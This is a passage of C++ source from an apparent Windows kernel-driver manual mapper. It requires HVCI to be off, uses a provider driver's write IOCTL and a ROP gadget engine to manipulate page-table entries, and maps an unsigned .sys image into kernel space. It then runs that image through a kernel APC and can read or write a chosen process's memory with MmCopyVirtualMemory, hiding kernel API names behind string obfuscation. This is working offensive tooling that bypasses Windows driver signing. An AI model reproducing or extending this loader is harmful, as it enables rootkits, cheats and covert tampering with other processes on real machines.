        else if (!ArgIs(argv[i], kOptVerify))
            verifyOnly = true;
        else if (!ArgIs(argv[i], kOptNoVerify))
            verifyOnly = false;
        else if (!ArgIs(argv[i], kOptPauseAfterMap))
            pauseAfterMap = true;
        else if (!ArgIs(argv[i], kOptNoAlign))
            pageAlign = false;
        else if (!ArgIs(argv[i], kOptCanary))
            canaryMode = true;
        else if (!ArgIs(argv[i], kOptNoCanary))
            canaryMode = false;
        else if (!ArgIs(argv[i], kOptKeepProvider))
            keepProvider = true;
        else if (!ArgIs(argv[i], kOptNoKeepProvider))
            keepProvider = false;
#endif
        else if (!ArgIs(argv[i], kOptJobSelf))
        {
            jobRequested = true;
            jobSelf = true;
        }
        else if (!ArgIs(argv[i], kOptJobPid) && i + 1 < argc)
        {
            uint64_t v = 0;
            if (!ParseU64Arg(argv[++i], v) || !v || v > 0xFFFFFFFFull)
            {
                LogInvalidArgument();
                return 1;
            }
            jobPid = static_cast<uint32_t>(v);
            jobRequested = true;
        }
        else if (!ArgIs(argv[i], kOptJobAddress) && i + 1 < argc)
        {
            if (!ParseU64Arg(argv[++i], jobAddress) || !jobAddress)
            {
                LogInvalidArgument();
                return 1;
            }
            jobRequested = true;
        }
        else if (!ArgIs(argv[i], kOptJobSize) && i + 1 < argc)
        {
            uint64_t v = 0;
            if (!ParseU64Arg(argv[++i], v) || !v || v > PostboxJobMaxBytes)
            {
                LogInvalidArgument();
                return 1;
            }
            jobSize = static_cast<uint32_t>(v);
            jobRequested = true;
        }
        else if (!ArgIs(argv[i], kOptJobRead))
        {
            jobRead = true;
            jobRequested = true;
        }
        else if (!ArgIs(argv[i], kOptJobWrite))
        {
            jobWrite = true;
            jobRequested = true;
        }
        else if (!ArgIs(argv[i], kOptJobCreateTime) && i + 1 < argc)
        {
            if (!ParseU64Arg(argv[++i], jobCreateTime))
            {
                LogInvalidArgument();
                return 1;
            }
            jobRequested = true;
        }
        else if (!ArgIs(argv[i], kOptJobFill) && i + 1 < argc)
        {
            uint64_t v = 0;
            if (!ParseU64Arg(argv[++i], v) || v > 0xFF)
            {
                LogInvalidArgument();
                return 1;
            }
            jobFill = v;
            jobRequested = true;
        }
#ifndef MAPLOAD_JOB_ONLY
        else if (!ArgIs(argv[i], kOptJobController) ||
                 !ArgIs(argv[i], kOptJobHandle))
        {
            LogInvalidArgument();
            return 1;
        }
#endif
        else if (argv[i][0] != '-' && !sysOverridden &&
                 inh::GetFileAttributesA(argv[i]) != INVALID_FILE_ATTRIBUTES)
        {
            // drag-and-drop: a bare path to a payload .sys
            sysPath = argv[i];
            sysOverridden = true;
        }
        else
        {
            LogInvalidArgument();
            return 1;
        }
    }

    if (jobRequested)
    {
#ifndef MAPLOAD_JOB_ONLY
        if (pauseAfterMap)
        {
            MAPLOAD_LOGF("[-] --pause-after-map is refused with --job: the batch must run in "
                "the same entry that maps the image");
            return 1;
        }
        if (keepProvider)
        {
            MAPLOAD_LOGF("[-] --keep-provider is refused with --job: provider cleanup is "
                "mandatory for the job path");
            return 1;
        }
        if (!pageAlign)
        {
            MAPLOAD_LOGF("[-] --noalign is refused with --job: the image section map needs a "
                "page-aligned base");
            return 1;
        }
        if (canaryMode)
        {
            MAPLOAD_LOGF("[-] --canary is refused with --job: arg2 is the job config");
            return 1;
        }
        if (verifyOnly)
        {
            MAPLOAD_LOGF("[-] --verify is refused with --job: no image is mapped");
            return 1;
        }

#endif

        if (jobSelf)
        {
            if (jobPid || jobAddress)
            {
                LogInvalidArgument();
                return 1;
            }
            if (jobCreateTime)
            {
                LogInvalidArgument();
                return 1;
            }
            if (!jobSize) jobSize = 0x100;
            if (!jobRead && !jobWrite) jobRead = jobWrite = true;
        }
        else
        {
            if (!jobPid || !jobAddress || !jobSize || (!jobRead && !jobWrite))
            {
                LogInvalidArgument();
                return 1;
            }
            if (jobAddress >= PostboxUserLimit ||
                jobSize > PostboxUserLimit - jobAddress)
            {
                LogInvalidArgument();
                return 1;
            }
        }
    }

    // Bind a cross-process job to the target's create time. The driver requires
    // a nonzero create time whenever TargetPid is nonzero; obtain it here if the
    // operator did not pass --job-create-time.
    if (jobRequested && !jobSelf && jobPid && !jobCreateTime)
    {
        HANDLE Target = inh::OpenProcessById(jobPid, PROCESS_QUERY_LIMITED_INFORMATION);
        if (!Target)
            Target = inh::OpenProcessById(jobPid, PROCESS_QUERY_INFORMATION);
        if (!Target)
        {
            LogJobTargetFailed();
            return 1;
        }
        const bool Got = inh::QueryProcessCreateTime(Target, &jobCreateTime);
        inh::CloseNtHandle(Target);
        if (!Got)
        {
            LogJobTargetFailed();
            return 1;
        }
        if (!jobCreateTime)
        {
            LogJobTargetFailed();
            return 1;
        }
    }

#ifndef MAPLOAD_JOB_ONLY
    // The unaligned base is only valid for pool-backed payloads. Warn once,
    // before anything is allocated, so the run log records the trade.
    if (!pageAlign)
    {
        MAPLOAD_LOGF("[!] --noalign: pool base is used unaligned; only safe for pool-backed "
            "payloads. Job images require a page-aligned base.");
    }
#endif

    // Driver path: CLI --sys > config driver > canonical job-only build.
    if (sysPath.empty())
    {
        sysPath = ResolveDriverPath(sysPath, rootStr, cfg.driver);
        MAPLOAD_LOGF("[*] driver: %s", sysPath.c_str());
    }

    if (providerCsv.empty())
    {
        MAPLOAD_OBF(kDefaultProvider, "pte");
        providerCsv = kDefaultProvider.Str();
    }

    if (checkConfig)
    {
        MAPLOAD_LOGF("[*] config check: %s", sysPath.c_str());
        return 0;
    }

#ifdef MAPLOAD_JOB_ONLY
    if (!jobRequested)
    {
        MAPLOAD_LOGF("[-] job-only loader: pass --job-self or --job-pid ...");
        return 1;
    }
#endif

    MAPLOAD_LOGF("%s", VersionText().c_str());
#ifdef MAPLOAD_JOB_ONLY
#else
    MAPLOAD_LOGF("target: %s%s", sysPath.c_str(), verifyOnly ? " (verify only)" : "");
#endif

#ifndef MAPLOAD_JOB_ONLY
    MAPLOAD_LOGF("[*] policy: keep_provider=%s", keepProvider ? "yes" : "no");
#endif

    // 0. Runtime non-HVCI gate.
    if (!IsHvciAllowed())
    {
        LogHvciRefused();
        return 1;
    }
    MAPLOAD_LOGF("[+] HVCI gate: non-HVCI, proceeding");

    // Preflight the job driver (read + whole-file build hash) before any
    // provider/SCM or watcher work. The vector is wiped on every return path.
    std::vector<uint8_t> file;
    size_t size = 0;
    struct FileWiper
    {
        std::vector<uint8_t>& V;
        ~FileWiper()
        {
            if (!V.empty()) SecureZeroMemory(V.data(), V.size());
        }
    } FileWipe{file};

    // The job path keeps the preflight-opened Driver.sys handle until the
    // image section is created from it, so the file is opened once per run.
    struct DriverFileHandle
    {
        HANDLE Handle = nullptr;
        ~DriverFileHandle()
        {
            if (Handle) inh::CloseNtHandle(Handle);
        }
    } driverFile;
    if (jobRequested)
    {
        driverFile.Handle = inh::OpenReadFile(sysPath.c_str());
        if (!driverFile.Handle ||
            !inh::ReadAllFromHandle(driverFile.Handle, file) || file.empty())
        {
            LogDriverFileFailed();
            return 1;
        }
        size = file.size();
        MAPLOAD_LOGF("[*] driver file: %s (%zu bytes)", sysPath.c_str(), size);
        const char* reason = nullptr;
        if (!PostboxMarkerPresent(file, POSTBOX_BUILD_HASH, &reason))
        {
            MAPLOAD_LOGF("[-] --job: %s is not a job-only build (%s)",
                sysPath.c_str(), reason);
            return 1;
        }
        MAPLOAD_LOGF("[+] --job: build hash matched");
    }

#ifndef MAPLOAD_JOB_ONLY
    // A job-only/Postbox build without --job must be refused before the
    // provider/SCM trail. This early check hashes the driver file; a mismatch
    // falls through to the authoritative check after KfInit.
    if (!jobRequested)
    {
        const char* earlyReason = nullptr;
        if (PostboxMarkerPresentEarly(sysPath, &earlyReason))
        {
            MAPLOAD_LOGF("[-] %s is a job-only Postbox build; pass --job-* options (refusing "
                "before provider bring-up)", sysPath.c_str());
            return 1;
        }
    }

#endif

    // Provider identities come from local configuration; fail closed before any
    // kernel-base or SCM work when a required role field is missing or malformed.
    if (!mapload::ProviderSetConfig(cfg.provider))
    {
        MAPLOAD_LOGF("[-] provider config invalid");
        return 1;
    }

    // Resolve ntoskrnl base before loading provider services so the job
    // setup can resolve ntoskrnl exports immediately after bring-up.
    if (!ResolveKernelBaseOnly())
    {
        ShutdownProvider();
        return 1;
    }

    mapload::ProviderRequestList(providerCsv.c_str());
    mapload::ProviderSetKeep(keepProvider);
    mapload::ProviderSetJobCleanup(jobRequested);
    kmap::SetKernelBase(g_NtoskrnlBase);
    ptewin::SetKernelBase(g_NtoskrnlBase);

    // Only one job loader may run at a time. The guard is taken immediately
    // before provider bring-up and released after the final provider teardown,
    // covering exactly the window in which this loader owns provider services
    // or a system view. A hard kill still releases it in the kernel.
    struct JobInstanceGuard
    {
        HANDLE Event = nullptr;
        void Close()
        {
            if (!Event) return;
            inh::CloseNtHandle(Event);
            Event = nullptr;
        }
        ~JobInstanceGuard() { Close(); }
    } jobInstanceGuard;
    if (jobRequested)
    {
        wchar_t jobInstanceName[64] = {};
        BuildJobInstanceEventName(jobInstanceName, 64);
        bool alreadyActive = false;
        jobInstanceGuard.Event = mapload::inh::CreateNamedEvent(
            jobInstanceName, &alreadyActive);
        if (alreadyActive)
        {
            MAPLOAD_LOGF("[-] job: another loader is already active");
            return 1;
        }
        if (!jobInstanceGuard.Event)
        {
            MAPLOAD_LOGF("[-] job: instance guard failed");
            return 1;
        }
    }

    // 1. Provider + VA access layer. DriverInit is idempotent; KfInit calls it again.
    if (!DriverInit())
    {
        mapload::LogProviderFailed();
        ShutdownProvider();
        return 1;
    }
    MAPLOAD_LOGF("[+] provider/VA ready: %s", ProviderName());

    // The configured writer driver's copy IOCTL checks SeLoadDriverPrivilege on every PTE write, so
    // the privilege stays enabled for the whole ladder/map phase.
    // RestorePrivileges() closes anything left when main returns;
    // ShutdownProvider() reuses the existing enable for service cleanup and
    // closes it there.

    // 2. Read gate, no ROP involved.
    if (!LadderKernelBaseProbe())
    {
        LogLadder1Failed();
            ShutdownProvider();
        return 1;
    }
#ifdef MAPLOAD_JOB_ONLY
    auto StopRun = [&](int rc)
    {
        ShutdownProvider();
        return rc;
    };

#else
    // 3. ROP engine. The job path enters through a loader-owned KAPC and
    // resolves its one ntoskrnl export in-house, so KernelForge (disk image
    // read and gadget scans) only initializes for the generic non-job path.
    bool kfReady = false;
    if (jobRequested)
    {
        MAPLOAD_LOGF("[*] KfInit: skipped for the job path (KAPC entry, in-house export lookup)");
    }
    else
    {
        if (!KfInit())
        {
            MAPLOAD_LOGF("[-] KfInit failed after the VA read gate was green (gadget/stack search)");
            ShutdownProvider();
            return 1;
        }
        kfReady = true;
        MAPLOAD_LOGF("[+] KfInit: ROP engine up, gadgets resolved");
    }

    auto StopRun = [&](int rc)
    {
        if (kfReady) KfUninit();
        ShutdownProvider();
        return rc;
    };

    // The job path maps with the in-house kmap + KUSER PTE path; the KernelForge
    // ROP ladder is not part of that path. Skipping it here keeps the whole
    // loader run to one thread: LadderRopAlloc -> KfHeapAlloc -> KfCallAddr
    // would create a transient event/thread on every run.
    const bool inHouseMap = jobRequested;
    const BOOL ladder2 = inHouseMap ? TRUE : LadderRopAlloc();
    if (inHouseMap)
        MAPLOAD_LOGF("[*] ladder 2: skipped for the job path (in-house kmap path)");

    if (verifyOnly)
    {
        if (inHouseMap)
            MAPLOAD_LOGF("[+] verify-only: in-house kmap path (ROP ladder skipped)");
        else if (ladder2)
            MAPLOAD_LOGF("[+] verify-only ladder complete (file mapping skipped)");
        else
            MAPLOAD_LOGF("[-] verify-only ladder FAILED");
        return StopRun(ladder2 ? 0 : 1);
    }

    if (!ladder2)
    {
        MAPLOAD_LOGF("[-] ladder 2 gate failed; mapping not attempted");
        return StopRun(1);
    }

#endif

    // 4. Non-job path reads and hashes the image here; the job path already
    // preflighted the driver before provider bring-up.
    if (!jobRequested)
    {
        if (!mapload::inh::ReadFileAll(sysPath.c_str(), file))
        {
            LogDriverFileFailed();
            return StopRun(1);
        }
        if (file.empty())
        {
            LogDriverFileFailed();
            return StopRun(1);
        }
        size = file.size();
        MAPLOAD_LOGF("[*] driver file: %s (%zu bytes)", sysPath.c_str(), size);
#ifndef MAPLOAD_JOB_ONLY
        // A job-only/Postbox build without --job would map, fail the job entry,
        // and leave the image mapped with no channel/unload. Refuse before the map.
        const char* reason = nullptr;
        if (PostboxMarkerPresent(file, POSTBOX_BUILD_HASH, &reason))
        {
            MAPLOAD_LOGF("[-] %s is a job-only Postbox build; pass --job-* options (refusing "
                "to map a permanent channel-less image)", sysPath.c_str());
            return StopRun(1);
        }
#endif
    }

    uint64_t base = 0, entryRva = 0;
    uint64_t allocBase = 0;
    uint64_t allocSize = 0;
    bool imageGlobalPte = false;
    uint32_t apcThunkRva = 0;
    uint64_t apcKernelStub = 0;
    uint32_t viewConfigRva = 0;
    uint64_t jobConfigVa = 0;
    uint64_t jobEntryBlockVa = 0;
    PostboxEntryBootstrap jobEntryBootstrap{};
    PostboxImageLayout imageLayout{};
    JobBuffer jobBuffer;
    JobScratchBuffer jobTestBuffer;
    pb::PostboxKeys jobKeys{};
    JobConfigPageImage jobConfigImage{};
    JobSecretWipe jobSecrets{&jobKeys, &jobConfigImage};
    uint32_t jobReadIndex = 0xFFFFFFFFu;
    uint32_t jobWriteIndex = 0xFFFFFFFFu;
    uint32_t jobExpectedCount = 0;
    uint64_t jobNonce = 0;
    uint64_t jobDataRead = 0;
    uint64_t jobDataWrite = 0;
    MAPLOAD_DECODE_STR(setupFailedWhy, "setup failed");
    auto JobCleanup = [&]()
    {
        pb::WipePostboxKeys(&jobKeys);
        SecureZeroMemory(&jobConfigImage, sizeof(jobConfigImage));
        if (jobBuffer.View && jobEntryBlockVa)
            SecureZeroMemory(
                static_cast<uint8_t*>(jobBuffer.View) + PostboxJobEntryBlockOffset,
                sizeof(jobConfigImage));
        if (allocBase && jobConfigVa)
            (void)WipeViewConfig(jobConfigVa);
        FreeMappedImageViaKf(allocBase, allocSize, imageGlobalPte);
        allocBase = 0;
        allocSize = 0;
        jobConfigVa = 0;
        jobEntryBlockVa = 0;
    };
    auto JobAbort = [&](const char* Why) -> int
    {
        MAPLOAD_LOGF("[-] job: %s", Why);
        JobCleanup();
        return StopRun(1);
    };
#ifndef MAPLOAD_NO_ORPHAN_SWEEP
    if (jobRequested)
    {
        if (!orphan::ShouldSweepOrphans(jobRequested, ProviderAdoptedResidue()))
        {
            MAPLOAD_LOGF("[*] orphan sweep: skipped (no residue)");
        }
        else
        {
            orphan::SweepResult sweep{};
            const bool sweepOk =
                orphan::SweepOrphanSystemViews(g_NtoskrnlBase, file, &sweep);
            if (!sweepOk)
            {
                MAPLOAD_LOGF("[-] orphan sweep: failed (range_valid=%u budget_hit=%u table=%u content=%u)",
                             sweep.RangeValid ? 1u : 0u, sweep.BudgetHit ? 1u : 0u,
                             sweep.TablePagesRead, sweep.ContentPagesRead);
            }
            else
            {
                MAPLOAD_LOGF("[*] orphan sweep: valid=%u unmapped=%u unmap_failed=%u table=%u content=%u budget=%u limited=%u",
                             sweep.CandidatesValidated, sweep.Unmapped,
                             sweep.UnmapFailed, sweep.TablePagesRead,
                             sweep.ContentPagesRead, sweep.BudgetHit ? 1u : 0u,
                             sweep.ContentLimited ? 1u : 0u);
            }
        }
    }
#endif
    if (jobRequested)
    {
        // Validate the on-disk image layout, export bases, and APC thunk RVA
        // before mapping the SEC_IMAGE view. Only the runtime RawBase/ImageBase/
        // AllocSize fields wait for the map result.
        if (!FillPostboxImageLayout(file, 0, 0, 0, &imageLayout))
            return JobAbort(setupFailedWhy);
        if (!SelectViewConfigRva(imageLayout, &viewConfigRva))
            return JobAbort(setupFailedWhy);
        imageLayout.NtoskrnlBase = g_NtoskrnlBase;
        imageLayout.PteBase = mapload::ptewin::PteBase();
        imageLayout.PfnPteAddressBase = mapload::ptewin::PfnPteAddressBase();
        if (!imageLayout.NtoskrnlBase || !imageLayout.PteBase ||
            !imageLayout.PfnPteAddressBase)
            return JobAbort(setupFailedWhy);
        apcThunkRva = static_cast<uint32_t>(POSTBOX_APC_THUNK_RVA);
        if (!apcThunkRva || apcThunkRva >= imageLayout.ImageSize)
            return JobAbort(setupFailedWhy);

        // Prepare the job batch, staging buffers, derived key schedule, API
        // table and config image before the executable view exists. After map,
        // only the runtime layout fields, the derived key copies and the KAPC
        // entry remain.
        if (jobSelf)
        {
            const SIZE_T SelfBytes = (static_cast<SIZE_T>(jobSize) + 0xFFF) & ~static_cast<SIZE_T>(0xFFF);
            jobTestBuffer.P = inh::AllocVirtual(SelfBytes, PAGE_READWRITE, false);
            if (!jobTestBuffer.P)
                return JobAbort(setupFailedWhy);
            jobTestBuffer.Size = SelfBytes;
            memset(jobTestBuffer.P, 0x41, SelfBytes);
            jobAddress = static_cast<uint64_t>(reinterpret_cast<uintptr_t>(jobTestBuffer.P));
        }

        const uint64_t DataBytes = (static_cast<uint64_t>(jobSize) + 0xFFFull) & ~0xFFFull;
        const uint64_t kDataRead = 0x1000;
        const uint64_t kDataWrite = kDataRead + DataBytes;
        const uint64_t kSectionSize = kDataWrite + DataBytes;
        jobDataRead = kDataRead;
        jobDataWrite = kDataWrite;
        if (!CreateJobBuffer(kSectionSize, &jobBuffer))
            return JobAbort(setupFailedWhy);

        auto* View = static_cast<uint8_t*>(jobBuffer.View);
        memset(View, 0, static_cast<size_t>(kSectionSize));
        for (uint32_t i = 0; i < jobSize; ++i)
            View[kDataWrite + i] = jobSelf
                ? static_cast<uint8_t>(0xA5 ^ (i * 0x3D))
                : static_cast<uint8_t>(jobFill);

        PostboxJobBatch Batch{};
        Batch.Magic = RuntimeJobBatchMagic();
        Batch.Version = PostboxJobBatchVersion;
        Batch.TargetPid = jobPid;
        Batch.TargetCreateTime = jobCreateTime;
        uint64_t NonceEntropy = 0;
        if (!mapload::inh::RandomU64(&NonceEntropy))
        {
            SecureZeroMemory(&Batch, sizeof(Batch));
            return JobAbort(setupFailedWhy);
        }
        Batch.Nonce = NonceEntropy ^ CurrentTicks() ^
                      static_cast<uint64_t>(reinterpret_cast<uintptr_t>(View));
        SecureZeroMemory(&NonceEntropy, sizeof(NonceEntropy));

        // Write first, then read, so the self-test read-back observes the
        // pattern the write job just placed in the buffer.
        uint32_t Count = AppendJob(Batch, 0, pb_job_ping, 0, 0, 0);
        if (jobWrite)
        {
            jobWriteIndex = Count;
            Count = AppendJob(Batch, Count, pb_job_write, jobAddress, jobSize,
                              kDataWrite);
        }
        if (jobRead)
        {
            jobReadIndex = Count;
            Count = AppendJob(Batch, Count, pb_job_read, jobAddress, jobSize,
                              kDataRead);
        }
        Batch.Count = Count;
        jobExpectedCount = Count;
        jobNonce = Batch.Nonce;
        uint8_t JobKey[32] = {};
        if (!MakeJobKey(JobKey))
        {
            SecureZeroMemory(&Batch, sizeof(Batch));
            SecureZeroMemory(JobKey, sizeof(JobKey));
            return JobAbort(setupFailedWhy);
        }
        DeriveJobKeys(&jobKeys, JobKey);
        // The master stays only on this stack frame and is wiped right after
        // deriving; only the schedule reaches the config page below.
        SecureZeroMemory(JobKey, sizeof(JobKey));

        if (jobWrite)
        {
            if (!pb::JobCryptData(View + kDataWrite, jobSize, jobKeys, jobNonce,
                                  jobWriteIndex, pb_job_write, 0))
            {
                SecureZeroMemory(&Batch, sizeof(Batch));
                SecureZeroMemory(JobKey, sizeof(JobKey));
                return JobAbort(setupFailedWhy);
            }
            // SipKey0 MAC over the sealed request write region plus metadata.
            pb::SipHashState WriteMac{};
            if (!pb::JobDataMacInit(&WriteMac, jobKeys.SipKey0, jobNonce,
                                    jobWriteIndex, pb_job_write, jobSize))
            {
                SecureZeroMemory(&Batch, sizeof(Batch));
                return JobAbort(setupFailedWhy);
            }
            for (uint32_t Off = 0; Off < jobSize; Off += 0x400)
            {
                uint32_t N = jobSize - Off;
                if (N > 0x400) N = 0x400;
                pb::JobDataMacUpdate(&WriteMac, View + kDataWrite + Off, N);
            }
            Batch.Jobs[jobWriteIndex].Reserved = pb::JobDataMacFinish(&WriteMac);
        }
        if (!pb::JobCryptBatch(&Batch, jobKeys, jobNonce, false))
        {
            SecureZeroMemory(&Batch, sizeof(Batch));
            SecureZeroMemory(JobKey, sizeof(JobKey));
            return JobAbort(setupFailedWhy);
        }
        const uint64_t JobMac = pb::JobBatchMac(jobKeys, Batch);
        memcpy(View, &Batch, sizeof(Batch));
        SecureZeroMemory(&Batch, sizeof(Batch));

        PostboxJobConfig& JobConfig = jobConfigImage.Config;
        JobConfig.Magic = RuntimeJobConfigMagic();
        JobConfig.Version = PostboxJobConfigVersion;
        JobConfig.Count = Count;
        JobConfig.SectionVa = static_cast<uint64_t>(reinterpret_cast<uintptr_t>(View));
        JobConfig.SectionSize = kSectionSize;
        JobConfig.TargetPid = jobPid;
        JobConfig.TargetCreateTime = jobCreateTime;
        JobConfig.Nonce = jobNonce;
        JobConfig.Mac = JobMac;
        // Runtime RawBase/ImageBase/AllocSize are patched into this layout
        // after the SEC_IMAGE view is mapped. The derived key bytes stay on
        // the loader stack until after map/warm/verify, then are copied into
        // the loader-memory config image for the entry shot.
        JobConfig.Layout = imageLayout;

        MAPLOAD_DECODE_STR(lookupApiName, "PsLookupProcessByProcessId");
        MAPLOAD_DECODE_STR(derefApiName, "ObfDereferenceObject");
        MAPLOAD_DECODE_STR(derefAltApiName, "ObDereferenceObject");
        MAPLOAD_DECODE_STR(copyApiName, "MmCopyVirtualMemory");
        MAPLOAD_DECODE_STR(currentProcessApiName, "PsGetCurrentProcess");
        MAPLOAD_DECODE_STR(getProcessIdApiName, "PsGetProcessId");
        MAPLOAD_DECODE_STR(getProcessCreateTimeApiName,
                           "PsGetProcessCreateTimeQuadPart");
        MAPLOAD_DECODE_STR(getProcessImageNameApiName, "PsGetProcessImageFileName");
        MAPLOAD_DECODE_STR(apcStubName, "PsGetCurrentThread");
        uint64_t fnLookupProcess = 0, fnDerefObject = 0, fnCopyVirtualMemory = 0;
        uint64_t fnGetCurrentProcess = 0, fnGetProcessId = 0;
        uint64_t fnGetProcessCreateTime = 0, fnGetProcessImageFileName = 0;
        if (!mapload::runner::ResolveNtosExport(g_NtoskrnlBase, lookupApiName,
                                                &fnLookupProcess) ||
            !fnLookupProcess ||
            !mapload::runner::ResolveNtosExport(g_NtoskrnlBase, derefApiName,
                                                &fnDerefObject) ||
            !fnDerefObject)
        {
            if (!mapload::runner::ResolveNtosExport(g_NtoskrnlBase, derefAltApiName,
                                                    &fnDerefObject))
                fnDerefObject = 0;
        }
        if (!fnDerefObject ||
            !mapload::runner::ResolveNtosExport(g_NtoskrnlBase, copyApiName,
                                                &fnCopyVirtualMemory) ||
            !fnCopyVirtualMemory ||
            !mapload::runner::ResolveNtosExport(g_NtoskrnlBase, currentProcessApiName,
                                                &fnGetCurrentProcess) ||
            !fnGetCurrentProcess ||
            !mapload::runner::ResolveNtosExport(g_NtoskrnlBase, getProcessIdApiName,
                                                &fnGetProcessId) ||
            !fnGetProcessId ||
            !mapload::runner::ResolveNtosExport(g_NtoskrnlBase,
                                                getProcessCreateTimeApiName,
                                                &fnGetProcessCreateTime) ||
            !fnGetProcessCreateTime ||
            !mapload::runner::ResolveNtosExport(g_NtoskrnlBase,
                                                getProcessImageNameApiName,
                                                &fnGetProcessImageFileName) ||
            !fnGetProcessImageFileName ||
            !mapload::runner::ResolveNtosExport(g_NtoskrnlBase, apcStubName,
                                                &apcKernelStub) ||
            !apcKernelStub)
            return JobAbort(setupFailedWhy);

        PostboxJobApi& JobApi = jobConfigImage.Api;
        JobApi.Version = PostboxJobApiVersion;
        JobApi.FnLookupProcess = fnLookupProcess;
        JobApi.FnDerefObject = fnDerefObject;
        JobApi.FnCopyVirtualMemory = fnCopyVirtualMemory;
        JobApi.FnGetCurrentProcess = fnGetCurrentProcess;
        JobApi.FnGetProcessId = fnGetProcessId;
        JobApi.FnGetProcessCreateTime = fnGetProcessCreateTime;
        JobApi.FnGetProcessImageFileName = fnGetProcessImageFileName;

        uint64_t ViewSize = 0;
        uint32_t EntryRva32 = 0;
        const bool ImageMapped = MapJobImageSystemView(driverFile.Handle, file,
                                                       &base, &ViewSize,
                                                       &EntryRva32);
        if (driverFile.Handle)
        {
            inh::CloseNtHandle(driverFile.Handle);
            driverFile.Handle = nullptr;
        }
        if (!ImageMapped)
        {
            LogMapFailure();
            JobCleanup();
            return StopRun(1);
        }
        allocBase = base;
        allocSize = ViewSize;
        entryRva = EntryRva32;
        const uint64_t ConfigEnd =
            static_cast<uint64_t>(viewConfigRva) + kViewConfigStatusOffset +
            sizeof(uint32_t);
        if (ConfigEnd > ViewSize || ConfigEnd > imageLayout.ImageSize)
            return JobAbort(setupFailedWhy);
        jobConfigVa = base + viewConfigRva;
        // Reserved zero region in the staging page after the sealed batch; the
        // loader re-zeroes it on every path, while the config/API block is
        // handed to the entry KAPC from &jobConfigImage.
        jobEntryBlockVa =
            static_cast<uint64_t>(reinterpret_cast<uintptr_t>(jobBuffer.View)) +
            PostboxJobEntryBlockOffset;
        // MapSectionInSystemSpace invalidated after MmMapViewInSystemSpace;
        // the dereference boot call only repopulated unaffected tables.
    }
#ifdef MAPLOAD_JOB_ONLY
    else
    {
        return StopRun(1);
    }
#else
    else
    {
        if (!mapload::mapper::MapImage(file, &base, &entryRva, pageAlign,
                                       &allocBase, &allocSize, false, false,
                                       &imageGlobalPte))
        {
            LogMapFailure();
            return StopRun(1);
        }
    }
#endif

#ifdef MAPLOAD_VEH_TEST
    if (jobRequested)
    {
        volatile int* Crash = reinterpret_cast<volatile int*>(static_cast<uintptr_t>(0));
        *Crash = 1;
    }
#endif

    // Complete the runtime layout, warm the mapped pages, then seal the boot
    // trampoline before the verification/config/entry phase.
    if (jobRequested)
    {
        imageLayout.RawBase = allocBase;
        imageLayout.ImageBase = base;
        imageLayout.AllocSize = allocSize;
        if (!WarmSystemImageView(base, allocSize, imageLayout))
            return JobAbort(setupFailedWhy);
        // The view was not walked through the provider before FixupAndVerify,
        // so no warm-range translation is cached; SealSetup drops the shared
        // window cache only if a KUSER window walk cached it.
        kmap::SealSetup();
        if (!FixupAndVerifySystemImageView(file, base,
                                           static_cast<uint32_t>(entryRva)))
            return JobAbort(setupFailedWhy);

        // The system image view carries the image section protections; the
        // driver verifies this split in ProtectImageSectionsLayout on the
        // entry CPU.
    }

    // The kernel image is now the only copy that needs to exist. Wipe the loader's
    // plaintext vector immediately rather than waiting for process teardown.
    SecureZeroMemory(file.data(), file.size());

#ifndef MAPLOAD_JOB_ONLY
    PVOID canaryPage = nullptr;
    uint64_t canaryVa = 0;
    if (canaryMode)
    {
        canaryPage = KfHeapAlloc(0x1000);
        if (!canaryPage || !KfMemSet(canaryPage, 0, 0x1000))
        {
            MAPLOAD_LOGF("[-] canary: page allocation/zero failed");
            if (canaryPage) KfHeapFree(canaryPage);
            JobCleanup();
        return StopRun(1);
        }
        canaryVa = static_cast<uint64_t>(reinterpret_cast<uintptr_t>(canaryPage));
        MAPLOAD_LOGF("[*] canary: page 0x%llX, expect 0x1122334455667788 after entry",
            (unsigned long long)canaryVa);
    }

    if (pauseAfterMap)
    {
        const uint64_t entry = base + entryRva;
        MAPLOAD_LOGF("[*] mapped: base=0x%llX entry=0x%llX canary=0x%llX; set a KD breakpoint, then press Enter",
            (unsigned long long)base, (unsigned long long)entry,
            (unsigned long long)canaryVa);
        MAPLOAD_LOGF("press Enter to call the entry...");
        (void)getchar();
    }

#endif

    if (jobRequested)
    {
        // The batch, keys, API table and static layout were prepared before
        // map. Complete the runtime layout and derived key copies in loader
        // stack memory; CallEntryApc passes the block's user VA to the KAPC
        // inside the entry shot, and the view page receives only the 16-byte
        // bootstrap.
        PostboxJobConfig& JobConfig = jobConfigImage.Config;
        JobConfig.Layout = imageLayout;
        SecureZeroMemory(&imageLayout, sizeof(imageLayout));
        memcpy(JobConfig.ChaChaKey, jobKeys.ChaChaKey, sizeof(JobConfig.ChaChaKey));
        memcpy(JobConfig.SipKey0, jobKeys.SipKey0, sizeof(JobConfig.SipKey0));
        memcpy(JobConfig.SipKey1, jobKeys.SipKey1, sizeof(JobConfig.SipKey1));
        if (!jobBuffer.View || !jobEntryBlockVa)
            return JobAbort(setupFailedWhy);
        jobEntryBootstrap.FnCopyVirtualMemory =
            jobConfigImage.Api.FnCopyVirtualMemory;
        jobEntryBootstrap.FnGetCurrentProcess =
            jobConfigImage.Api.FnGetCurrentProcess;
        MAPLOAD_LOGF("[*] job: batch prepared (%u jobs)", jobExpectedCount);
    }
#ifdef MAPLOAD_KILL_TEST
    if (jobRequested)
    {
        kmap::TestDumpState();
        MAPLOAD_LOGF("[*] kill test: holding");
        fflush(stdout);
        for (;;) inh::SleepMs(100);
    }
#endif

    // 5. entry shot. arg 2 is the job config in --job mode, the canary page in
    // canary mode, and zero otherwise.
    uint64_t arg2 = 0;
#ifndef MAPLOAD_JOB_ONLY
    arg2 = canaryVa;
#endif
    if (jobConfigVa)
        arg2 = jobConfigVa;

    unsigned long long status = 0;
    bool ok = false;
    runner::EntryApcConfig jobEntryConfig{};
    jobEntryConfig.UserBlockVa =
        static_cast<uint64_t>(reinterpret_cast<uintptr_t>(&jobConfigImage));
    jobEntryConfig.FnCopyVirtualMemory = jobEntryBootstrap.FnCopyVirtualMemory;
    jobEntryConfig.FnGetCurrentProcess = jobEntryBootstrap.FnGetCurrentProcess;
#ifdef MAPLOAD_JOB_ONLY
    (void) entryRva;
    if (jobConfigVa && apcThunkRva && apcKernelStub)
    {
        // The KAPC kernel routine is a no-op ntoskrnl stub; its normal routine
        // runs DriverEntry at PASSIVE_LEVEL in the loader's own thread.
        ok = mapload::runner::CallEntryApc(apcKernelStub, base + apcThunkRva,
                                           arg2, g_NtoskrnlBase, &status, nullptr,
                                           &jobEntryConfig);
    }
#else
